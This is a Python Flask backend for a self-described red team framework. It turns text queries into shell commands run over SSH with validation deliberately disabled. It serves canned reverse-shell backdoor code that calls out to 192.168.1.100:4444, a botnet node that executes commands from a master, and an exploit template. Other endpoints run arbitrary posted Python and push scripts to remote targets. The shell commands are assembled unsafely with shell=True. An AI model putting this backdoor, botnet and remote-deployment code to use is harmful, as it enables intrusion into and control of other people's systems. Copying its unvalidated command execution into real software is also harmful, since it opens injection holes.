# Backend for Cybersecurity Framework
from flask import Flask, request, jsonify
from flask_cors import CORS
import subprocess
import os
import requests

app = Flask(__name__)
CORS(app)

# Security validation function (disabled for red team exercises)
def validate_command(command):
    # No restrictions for red team operations
    return True, ""

# NLP processing (simplified)
def process_nlp(query):
    # Enhanced mapping for common cybersecurity tasks
    query_lower = query.lower()
    if 'scan network' in query_lower or 'network scan' in query_lower:
        return 'nmap -sV -O'
    elif 'check ports' in query_lower or 'open ports' in query_lower:
        return 'netstat -tuln'
    elif 'list processes' in query_lower or 'running processes' in query_lower:
        return 'ps aux'
    elif 'check firewall' in query_lower or 'firewall status' in query_lower:
        return 'ufw status'
    elif 'scan for vulnerabilities' in query_lower or 'vulnerability scan' in query_lower:
        return 'nmap --script vuln'
    elif 'check disk usage' in query_lower or 'disk space' in query_lower:
        return 'df -h'
    elif 'list users' in query_lower or 'user accounts' in query_lower:
        return 'cat /etc/passwd'
    elif 'check logs' in query_lower or 'system logs' in query_lower:
        return 'tail -f /var/log/syslog'
    elif 'update system' in query_lower or 'system update' in query_lower:
        return 'apt update && apt upgrade'
    elif 'list tools' in query_lower or 'available tools' in query_lower:
        return 'ls /usr/bin | grep -E "(nmap|netstat|ps|ufw|tail|cat|apt|metasploit|burp|wireshark|john|hydra)"'
    elif 'exploit' in query_lower or 'metasploit' in query_lower:
        return 'msfconsole'
    elif 'password crack' in query_lower or 'crack passwords' in query_lower:
        return 'john --help'
    elif 'brute force' in query_lower or 'hydra' in query_lower:
        return 'hydra -h'
    elif 'packet capture' in query_lower or 'sniff' in query_lower:
        return 'tcpdump -i eth0'
    elif 'web proxy' in query_lower or 'intercept' in query_lower:
        return 'burpsuite'
    else:
        return 'echo "Command not recognized. Try: scan network, exploit, password crack, etc."'

# Execute command on Ninja OS (assuming via subprocess or SSH)
def execute_on_ninja(command):
    # Assume Ninja OS is accessible via SSH (replace with actual details)
    ssh_host = 'ninja-os-host'  # Replace with actual host
    ssh_user = 'user'  # Replace with actual user
    ssh_key = '/path/to/key'  # Replace with actual key
    try:
        full_command = f'ssh -i {ssh_key} {ssh_user}@{ssh_host} "{command}"'
        result = subprocess.run(full_command, shell=True, capture_output=True, text=True)
        return result.stdout, result.stderr
    except Exception as e:
        return "", str(e)

# List available tools on Ninja OS
def list_tools():
    command = 'ls /usr/bin | head -20'  # List some tools
    stdout, stderr = execute_on_ninja(command)
    return stdout, stderr

@app.route('/execute', methods=['POST'])
def execute():
    data = request.json
    query = data.get('query')
    if not query:
        return jsonify({'error': 'No query provided'}), 400
    
    # Process NLP
    command = process_nlp(query)
    
    # Validate
    valid, error = validate_command(command)
    if not valid:
        return jsonify({'error': error}), 403
    
    # Execute
    stdout, stderr = execute_on_ninja(command)
    
    return jsonify({
        'command': command,
        'output': stdout,
        'error': stderr,
        'explanation': 'Executed command based on your request.'
    })

@app.route('/list_tools', methods=['GET'])
def list_tools_route():
    stdout, stderr = list_tools()
    return jsonify({
        'tools': stdout.split('\n'),
        'error': stderr
    })

@app.route('/suggestions', methods=['GET'])
def get_suggestions():
    # Preemptive suggestions based on common red team workflows
    suggestions = [
        "Scan the network for open ports",
        "Check for running processes",
        "Scan for vulnerabilities",
        "List user accounts",
        "Check system logs",
        "Update the system",
        "Run a password cracking tool",
        "Start packet capture",
        "Launch Metasploit",
        "Check firewall status",
        "Search for exploits online",
        "Generate backdoor code",
        "Generate botnet code",
        "Generate exploit code",
        "Deploy script to remote host",
        "Send exploit over internet"
    ]
    return jsonify({'suggestions': suggestions})

@app.route('/search_exploits', methods=['POST'])
def search_exploits():
    data = request.json
    query = data.get('query', '')
    if not query:
        return jsonify({'error': 'No query provided'}), 400
    
    # Search for exploits using a public API or simulation
    try:
        # Using Exploit-DB search API (example)
        response = requests.get(f'https://www.exploit-db.com/search?q={query}')
        if response.status_code == 200:
            exploits = response.text  # Simplified, in real use parse HTML or use API
            return jsonify({
                'exploits': exploits[:500],  # Truncate for demo
                'explanation': f'Searched for exploits related to "{query}". Use Metasploit or manual exploitation.'
            })
        else:
            return jsonify({'error': 'Failed to search exploits'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/generate_code', methods=['POST'])
def generate_code():
    data = request.json
    query = data.get('query', '')
    if not query:
        return jsonify({'error': 'No query provided'}), 400
    
    # Generate code based on query (simplified AI-like response)
    code_snippets = {
        'backdoor': '''
import socket
import subprocess

def backdoor(host, port):
    s = socket.socket()
    s.connect((host, port))
    while True:
        command = s.recv(1024).decode()
        if command.lower() == 'exit':
            break
        output = subprocess.getoutput(command)
        s.send(output.encode())
    s.close()

backdoor('192.168.1.100', 4444)
''',
        'botnet': '''
import threading
import socket

def botnet_node(master_host, master_port):
    s = socket.socket()
    s.connect((master_host, master_port))
    while True:
        data = s.recv(1024).decode()
        if not data:
            break
        # Execute command and send back result
        result = subprocess.getoutput(data)
        s.send(result.encode())
    s.close()

# Start multiple nodes
for i in range(10):
    threading.Thread(target=botnet_node, args=('master', 9999)).start()
''',
        'exploit': '''
import requests

def exploit(target):
    url = f"http://{target}/vulnerable_endpoint"
    payload = {"exploit": "code here"}
    response = requests.post(url, json=payload)
    return response.text

print(exploit('target.com'))
'''
    }
    
    # Match query to code type
    query_lower = query.lower()
    if 'backdoor' in query_lower:
        code = code_snippets['backdoor']
        explanation = 'Generated a basic backdoor script in Python.'
    elif 'botnet' in query_lower:
        code = code_snippets['botnet']
        explanation = 'Generated a simple botnet node script.'
    elif 'exploit' in query_lower:
        code = code_snippets['exploit']
        explanation = 'Generated an exploit template.'
    else:
        code = '# No matching code found'
        explanation = 'Please specify backdoor, botnet, or exploit.'
    
    return jsonify({
        'code': code,
        'explanation': explanation
    })

@app.route('/execute_code', methods=['POST'])
def execute_code():
    data = request.json
    code = data.get('code', '')
    if not code:
        return jsonify({'error': 'No code provided'}), 400
    
    # Execute the code on Ninja OS (assuming Python code)
    try:
        # For demo, assume it's Python code to execute
        result = subprocess.run(['python3', '-c', code], capture_output=True, text=True, timeout=30)
        return jsonify({
            'output': result.stdout,
            'error': result.stderr,
            'explanation': 'Executed the generated code on Ninja OS.'
        })
    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Code execution timed out'}), 408
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/deploy_script', methods=['POST'])
def deploy_script():
    data = request.json
    code = data.get('code', '')
    target = data.get('target', 'remote-system')  # Default target
    if not code:
        return jsonify({'error': 'No code provided'}), 400
    
    # Simulate deploying script over the internet via Ninja OS
    try:
        # For demo, simulate sending via scp or wget
        deploy_command = f'echo "{code}" | ssh {target} "cat > /tmp/deployed_script.py && chmod +x /tmp/deployed_script.py"'
        result = subprocess.run(deploy_command, shell=True, capture_output=True, text=True, timeout=30)
        
        if result.returncode == 0:
            return jsonify({
                'output': f'Script deployed to {target}',
                'error': '',
                'explanation': f'Successfully sent script over the internet to {target} via Ninja OS.'
            })
        else:
            return jsonify({
                'output': '',
                'error': result.stderr,
                'explanation': 'Failed to deploy script.'
            })
    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Deployment timed out'}), 408
    except Exception as e:
        return jsonify({'error': str(e)}), 500

if __name__ == '__main__':
    app.run(debug=True)